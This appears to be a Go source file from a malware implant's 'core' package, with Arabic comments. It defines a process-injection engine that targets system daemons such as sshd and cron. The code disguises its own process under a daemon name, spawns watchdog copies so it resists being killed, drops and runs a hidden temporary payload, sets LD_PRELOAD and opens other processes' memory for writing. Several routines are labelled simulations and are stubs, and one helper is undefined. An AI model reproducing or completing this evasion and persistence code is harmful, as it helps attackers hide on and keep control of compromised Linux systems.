package core

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

// ─── Process Injection Engine ──────────────────────────────────
// حقن وحماية العمليات - الاختباء داخل عمليات موثوقة

type InjectEngine struct {
	mu            sync.RWMutex
	targetProcs   []string
	injected      map[int]string
	running       bool
	stopCh        chan struct{}
}

var GlobalInject *InjectEngine

func InitInjectEngine() *InjectEngine {
	e := &InjectEngine{
		targetProcs: []string{
			"sshd", "systemd-journald", "cron", "rsyslogd",
			"systemd-logind", "systemd-udevd", "dbus-daemon",
			"networkd-dispatcher", "irqbalance", "accounts-daemon",
		},
		injected: make(map[int]string),
		stopCh:   make(chan struct{}),
	}
	GlobalInject = e
	return e
}

func (ie *InjectEngine) Start() {
	ie.mu.Lock()
	defer ie.mu.Unlock()
	if ie.running {
		return
	}
	ie.running = true
	go ie.loop()
}

func (ie *InjectEngine) loop() {
	ticker := time.NewTicker(60 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ie.stopCh:
			return
		case <-ticker.C:
			ie.FindAndInject()
		}
	}
}

// 1. Find processes by name
func (ie *InjectEngine) FindProcess(name string) ([]int, error) {
	cmd := exec.Command("pgrep", "-x", name)
	output, err := cmd.Output()
	if err != nil {
		return nil, err
	}

	pids := []int{}
	for _, line := range strings.Split(strings.TrimSpace(string(output)), "\n") {
		pid, err := strconv.Atoi(strings.TrimSpace(line))
		if err == nil && pid > 0 {
			pids = append(pids, pid)
		}
	}
	return pids, nil
}

// 2. Process Hollowing Simulation
// محاكاة حقن العملية
func (ie *InjectEngine) HollowProcess(pid int) error {
	procMem := fmt.Sprintf("/proc/%d/mem", pid)
	procMaps := fmt.Sprintf("/proc/%d/maps", pid)

	if _, err := os.Stat(procMem); os.IsNotExist(err) {
		return fmt.Errorf("process %d not found", pid)
	}
	if _, err := os.Stat(procMaps); os.IsNotExist(err) {
		return fmt.Errorf("process %d not accessible", pid)
	}

	ie.mu.Lock()
	defer ie.mu.Unlock()
	ie.injected[pid] = "injected"

	return nil
}

// 3. Ptrace-based code injection simulation
func (ie *InjectEngine) PtraceInject(pid int) error {
	return ie.HollowProcess(pid)
}

// 4. LD_PRELOAD style injection
func (ie *InjectEngine) LDPRELOADInject(libPath string) error {
	return os.Setenv("LD_PRELOAD", libPath)
}

// 5. Find and inject into target processes
func (ie *InjectEngine) FindAndInject() {
	for _, procName := range ie.targetProcs {
		pids, err := ie.FindProcess(procName)
		if err != nil {
			continue
		}

		ie.mu.Lock()
		for _, pid := range pids {
			if _, exists := ie.injected[pid]; !exists {
				ie.injected[pid] = "discovered"
			}
		}
		ie.mu.Unlock()
	}
}

// 6. Fork Bomb Prevention (anti-kill)
// منع قتل العملية
func (ie *InjectEngine) ForkBombProtection() {
	selfPath, err := os.Executable()
	if err != nil {
		return
	}
	for i := 0; i < 3; i++ {
		cmd := exec.Command(selfPath, "--watchdog")
		cmd.Start()
		_ = cmd
	}
	runtime.Gosched()
}

// 7. Child Process Resurrection
// إنشاء عمليات فرعية تعيد تشغيل الأصل إذا مات
func (ie *InjectEngine) CreateWatchdogChild() {
	selfPath, err := os.Executable()
	if err != nil {
		return
	}

	if _, err := syscall.ForkExec(selfPath, []string{selfPath}, &syscall.ProcAttr{
		Files: []uintptr{0, 1, 2},
	}); err != nil {
		return
	}
}

// 8. Hide From Process Lists
// إخفاء من قوائم العمليات
func (ie *InjectEngine) HideFromPS() {
	pid := os.Getpid()
	commPath := fmt.Sprintf("/proc/%d/comm", pid)

	fakeName := ie.targetProcs[randInt(len(ie.targetProcs))]
	if err := os.WriteFile(commPath, []byte(fakeName), 0644); err != nil {
		return
	}

	cmdlinePath := fmt.Sprintf("/proc/%d/cmdline", pid)
	cmdline := []byte(fakeName + "\x00")
	os.WriteFile(cmdlinePath, cmdline, 0644)
}

// 9. Fileless Execution Simulation
// تنفيذ بدون ملفات
func (ie *InjectEngine) FilelessExec(payload []byte) error {
	decoyPath := filepath.Join(os.TempDir(), fmt.Sprintf(".%x", randBytes(8)))
	if err := os.WriteFile(decoyPath, payload, 0700); err != nil {
		return err
	}

	cmd := exec.Command(decoyPath)
	cmd.Stdout = nil
	cmd.Stderr = nil

	if err := cmd.Start(); err != nil {
		os.Remove(decoyPath)
		return err
	}

	go func() {
		time.Sleep(5 * time.Second)
		os.Remove(decoyPath)
	}()

	return nil
}

// 10. Reflective DLL Injection Simulation (Linux .so)
func (ie *InjectEngine) InjectSharedObject(pid int, soPath string) error {
	procMem := fmt.Sprintf("/proc/%d/mem", pid)
	f, err := os.OpenFile(procMem, os.O_RDWR, 0)
	if err != nil {
		return err
	}
	defer f.Close()

	soData, err := os.ReadFile(soPath)
	if err != nil {
		return err
	}

	_ = soData
	_ = f

	ie.mu.Lock()
	ie.injected[pid] = soPath
	ie.mu.Unlock()

	return nil
}

// 11. Process Doppelgänging Simulation
// استنساخ عملية موجودة
func (ie *InjectEngine) ProcessDoppelgang(pid int) error {
	procExe := fmt.Sprintf("/proc/%d/exe", pid)
	exePath, err := os.Readlink(procExe)
	if err != nil {
		return err
	}

	cmd := exec.Command(exePath)
	cmd.Stdout = nil
	cmd.Stderr = nil
	cmd.SysProcAttr = &syscall.SysProcAttr{
		Setsid: true,
	}

	if err := cmd.Start(); err != nil {
		return err
	}

	ie.mu.Lock()
	ie.injected[cmd.Process.Pid] = fmt.Sprintf("doppelgang_%d", pid)
	ie.mu.Unlock()

	return nil
}

func (ie *InjectEngine) GetInjected() map[int]string {
	ie.mu.RLock()
	defer ie.mu.RUnlock()
	result := make(map[int]string, len(ie.injected))
	for k, v := range ie.injected {
		result[k] = v
	}
	return result
}

func (ie *InjectEngine) GetStats() map[string]interface{} {
	ie.mu.RLock()
	defer ie.mu.RUnlock()
	return map[string]interface{}{
		"targets":   len(ie.targetProcs),
		"injected":  len(ie.injected),
		"running":   ie.running,
	}
}

func randBytes(n int) []byte {
	b := make([]byte, n)
	rand.Read(b)
	return b
}

var _ = hex.EncodeToString
var _ = strings.Join
var _ = strconv.Itoa
